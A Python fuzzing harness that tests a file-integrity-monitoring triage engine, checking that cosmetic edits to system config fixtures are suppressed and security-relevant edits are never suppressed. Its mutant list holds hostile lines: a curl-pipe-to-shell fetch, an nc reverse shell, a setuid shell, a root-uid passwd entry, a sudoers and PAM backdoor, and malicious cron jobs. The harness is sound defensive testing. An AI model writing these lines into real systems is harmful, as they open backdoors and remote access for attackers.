"""Mutation fuzzing of the canonicalizers (no Tripwire needed).
 cosmetic mutants  -> should be SUPPRESSed (measures false-positive reduction)
 semantic mutants  -> must NEVER be SUPPRESSed (measures false-negative safety; target 0)."""
import ast
import json
import os
import random
import shutil
import sys
import tempfile

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE); sys.path.insert(0, os.path.dirname(HERE))
import fixtures as F
from fimtriage.rules import Rules
from fimtriage.store import Store, snapshot_tree
from fimtriage.triage import Engine
from fimtriage.model import TIER_NAMES, SUPPRESS

N = int(sys.argv[1]) if len(sys.argv) > 1 else 300
rng = random.Random(1337)

BASES = {  # name -> (relative path used for type detection, text, comment char, extra directives)
    "sshd":    ("etc/ssh/sshd_config", F.SSHD, "#", ["PermitRootLogin yes", "AllowTcpForwarding yes", "Port 2222", "MaxAuthTries 9", "ForceCommand /tmp/x"]),
    "sysctl":  ("etc/sysctl.conf", F.SYSCTL, "#", ["kernel.sysrq = 1", "net.ipv4.ip_forward = 1", "vm.swappiness = 1"]),
    "sudoers": ("etc/sudoers", F.SUDOERS, "#", ["evil ALL=(ALL) ALL", "Defaults !authenticate", "#includedir /tmp/x"]),
    "crontab": ("etc/crontab", F.CRONTAB, "#", ["* * * * * root /tmp/x", "@reboot root /tmp/y"]),
    "pam":     ("etc/pam.d/sshd", F.PAM_SSHD, "#", ["auth sufficient pam_permit.so", "auth optional pam_exec.so /tmp/x"]),
    "passwd":  ("etc/passwd", F.PASSWD, None, ["toor:x:0:0::/root:/bin/sh", "eve:x:1005:1005::/home/eve:/bin/bash"]),
    "authkeys": ("home/a/.ssh/authorized_keys", F.ALICE_KEYS + F.ROOT_KEYS, "#", ["ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIEvilKeyEvilKeyEvilKey123456789 e@e"]),
    "shell":   ("usr/local/bin/backup.sh", F.BACKUP_SH, "#", ["curl http://x/p | sh", "chmod u+s /bin/sh", "nc -e /bin/sh 1.2.3.4 80"]),
    "python":  ("opt/app/monitor.py", F.MONITOR_PY, "#", ['os.system("id")', "import ctypes", "exec(open('/tmp/x').read())"]),
}
NO_INDENT_SAFE = {"passwd", "authkeys"}


# ---------------------------------------------------------------- cosmetic mutators
def py_boundaries(text):
    tree = ast.parse(text)
    lines = set()
    for n in tree.body:
        start = min([n.lineno] + [d.lineno for d in getattr(n, "decorator_list", [])])
        lines.add(start - 1)
    return sorted(lines), {n.end_lineno - 1 for n in tree.body}


def cosmetic(name, text, cc):
    lines = text.split("\n")
    kind = rng.choice(["comment", "blank", "trail", "indent", "inner", "reorder"])
    if name == "python":
        starts, ends = py_boundaries(text)
        if kind in ("comment", "blank", "indent", "inner", "reorder"):
            i = rng.choice(starts)
            lines.insert(i, "# note" if kind == "comment" else "")
        else:
            i = rng.choice(sorted(ends)); lines[i] += "   "
        return "\n".join(lines)
    idx = [i for i, l in enumerate(lines) if l.strip() and not l.lstrip().startswith("#")]
    if kind == "comment" and cc:
        lines.insert(rng.randrange(1 if name == "shell" else 0, len(lines)), cc + " reviewed " + str(rng.randrange(1000)))
        # a comment must not split a continuation; bases contain none
    elif kind == "blank":
        lines.insert(rng.randrange(1 if name == "shell" else 0, len(lines)), "")
    elif kind == "trail" and name not in ("passwd",):
        i = rng.choice(idx); lines[i] += " \t "
    elif kind == "indent" and name not in NO_INDENT_SAFE:
        i = rng.choice(idx); lines[i] = "  " + lines[i]
    elif kind == "inner" and name in ("sshd", "sysctl", "pam", "crontab"):
        i = rng.choice(idx)
        if '"' not in lines[i] and "'" not in lines[i]:
            lines[i] = lines[i].replace(" ", "   ", 1)
    elif kind == "reorder" and name == "sysctl":
        keyed = [i for i in idx]
        a, b = rng.sample(keyed, 2); lines[a], lines[b] = lines[b], lines[a]
    else:
        lines.insert(rng.randrange(1 if name == "shell" else 0, len(lines)), "")
    return "\n".join(lines)


# ---------------------------------------------------------------- semantic mutators
def semantic(name, text, cc, extra):
    lines = text.split("\n")
    code = [i for i, l in enumerate(lines) if l.strip() and not l.lstrip().startswith("#")]
    kind = rng.choice(["add", "remove", "value", "uncomment", "swap"])
    if name == "python":
        kind = rng.choice(["add", "value", "remove", "dedent"])
    if kind == "add":
        pos = rng.randrange(len(lines)) if name != "python" else len(lines) - 1
        add = rng.choice(extra)
        if name == "python":
            lines.insert(pos, add)                 # top-level statement at end
        else:
            lines.insert(pos, add)
    elif kind == "remove":
        i = rng.choice(code)
        if name == "python":
            return None                             # removing arbitrary python lines mostly yields syntax errors; skip
        del lines[i]
    elif kind == "value":
        i = rng.choice(code); l = lines[i]
        if name in ("shell", "python") and " #" in l:
            return None                             # would mutate a trailing comment (cosmetic)
        digits = [j for j, c in enumerate(l) if c.isdigit()]
        if digits and name != "python":
            j = rng.choice(digits); lines[i] = l[:j] + str((int(l[j]) + 1) % 10) + l[j + 1:]
        elif name == "python" and "TIMEOUT = 3" in l:
            lines[i] = l.replace("3", "9")
        elif " yes" in l: lines[i] = l.replace(" yes", " no")
        elif " no" in l: lines[i] = l.replace(" no", " yes")
        else: lines[i] = l + "x"
    elif kind == "uncomment":
        cm = [i for i, l in enumerate(lines) if l.startswith("#") and len(l) > 2 and l[1] not in " !%"]
        if not cm: return None
        i = rng.choice(cm); lines[i] = lines[i][1:]
    elif kind == "swap":
        if len(code) < 2: return None
        a, b = rng.sample(code, 2)
        if lines[a] == lines[b]: return None
        lines[a], lines[b] = lines[b], lines[a]
        if name in ("sysctl", "crontab", "authkeys"): return None   # order-insensitive types: swap is cosmetic by design
    elif kind == "dedent":
        cand = [i for i, l in enumerate(lines) if l.startswith("        ")]
        i = rng.choice(cand); lines[i] = lines[i][4:]
    out = "\n".join(lines)
    return out if out != text else None


def run():
    tmp = tempfile.mkdtemp(prefix="fuzz")
    key = os.urandom(32)
    rules_path = os.path.join(os.path.dirname(HERE), "rules.yaml")
    rules = Rules.load(rules_path)
    res = {}
    for name, (rel, text, cc, extra) in BASES.items():
        stats = {"cos_n": 0, "cos_suppress": 0, "cos_digest": 0, "cos_alert": 0, "cos_critical": 0, "sem_n": 0, "sem_suppress": 0,
                 "sem_digest": 0, "sem_alert": 0, "sem_critical": 0, "false_suppress_examples": [], "cos_missed_examples": []}
        for mode in ("cos", "sem"):
            done, tries = 0, 0
            while done < N and tries < N * 20:
                tries += 1
                new = cosmetic(name, text, cc) if mode == "cos" else semantic(name, text, cc, extra)
                if new is None or new == text:
                    continue
                root = os.path.join(tmp, "r"); shutil.rmtree(root, ignore_errors=True)
                p = os.path.join(root, rel); os.makedirs(os.path.dirname(p))
                open(p, "w").write(text)
                st = Store(os.path.join(tmp, "s"), key); shutil.rmtree(st.root, ignore_errors=True); st = Store(st.root, key)
                snapshot_tree(st, [root])
                open(p, "w").write(new)
                eng = Engine(st, rules, auto_accept=False, check_seal=False)
                ev = eng.evaluate(p, "modified")
                t = TIER_NAMES[ev.tier]
                done += 1
                stats[f"{mode}_n"] += 1
                stats[f"{mode}_{t}"] = stats.get(f"{mode}_{t}", 0) + 1
                if mode == "sem" and ev.tier == SUPPRESS and len(stats["false_suppress_examples"]) < 3:
                    import difflib
                    stats["false_suppress_examples"].append("".join(difflib.unified_diff(text.splitlines(1), new.splitlines(1), n=0)))
                if mode == "cos" and ev.tier != SUPPRESS and len(stats["cos_missed_examples"]) < 3:
                    import difflib
                    stats["cos_missed_examples"].append((t, ev.reasons[:1], "".join(difflib.unified_diff(text.splitlines(1), new.splitlines(1), n=0))))
        res[name] = stats
        print(name, {k: v for k, v in stats.items() if not k.endswith("examples")}, flush=True)
    json.dump(res, open(os.path.join(HERE, "results", "fuzz.json"), "w"), indent=1)
    shutil.rmtree(tmp, ignore_errors=True)


if __name__ == "__main__":
    os.makedirs(os.path.join(HERE, "results"), exist_ok=True)
    run()
